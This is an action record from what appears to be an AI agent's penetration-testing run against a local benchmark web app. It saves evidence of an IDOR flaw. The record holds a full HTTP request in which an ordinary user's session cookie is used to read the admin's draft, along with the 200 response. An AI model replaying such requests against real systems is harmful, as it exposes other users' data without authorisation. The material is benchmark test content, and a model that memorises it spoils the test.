# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task63c3fdc6-32e0-498b-a3f9-d98baad50298_idor_越权验证读取他人与_admin_草稿/tool_calls/1_do_http_request_a10_get_edit_draft_1/combined_output.txt","command":"GET /edit_draft/1 with Cookie: session=.eJwlzjkO... (raideruser01)","evidence_content":"IDOR 越权读取管理员草稿（attempt=10 一手 HTTP 交换）。\n\n请求：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n\n响应：\nHTTP/1.1 200 OK\nServer: Werkzeug/3.0.6 Python/3.8.17\nDate: Mon, 14 Dec 2026 05:30:02 GMT\nContent-Type: text/html; charset=utf-8\nVary: Cookie\nConnection: close\nContent-Length: 1869\n\n正文：\n\u003ctitle\u003eEdit Draft\u003c/title\u003e\n\u003cform method=\"POST\" action=\"/edit_draft/1\"\u003e\n\u003clabel class=\"form-control-label\" for=\"title\"\u003eTitle\u003c/label\u003e\n\u003cinput class=\"form-control form-control-lg\" id=\"title\" maxlength=\"100\" minlength=\"1\" name=\"title\" required type=\"text\" value=\"admin_draft\"\u003e\n\u003clabel class=\"form-control-label\" for=\"content\"\u003eContent\u003c/label\u003e\n\u003ctextarea class=\"form-control form-control-lg\" id=\"content\" name=\"content\" required\u003e\u003c/textarea\u003e\n\n控制含义：普通账号 raideruser01 携带自身会话请求他人（admin）草稿 ID=1，服务端返回 200 并完整渲染 title=admin_draft，未做对象级属主校验 → IDOR 成立。","evidence_id":"idor_other_user_draft","identifier":"save_idor_contract_evidence_a10","tool_call_id":"call_00_qwok8yy1w2gwdl1w2egepsg8","tool_name":"do_http_request"}
```

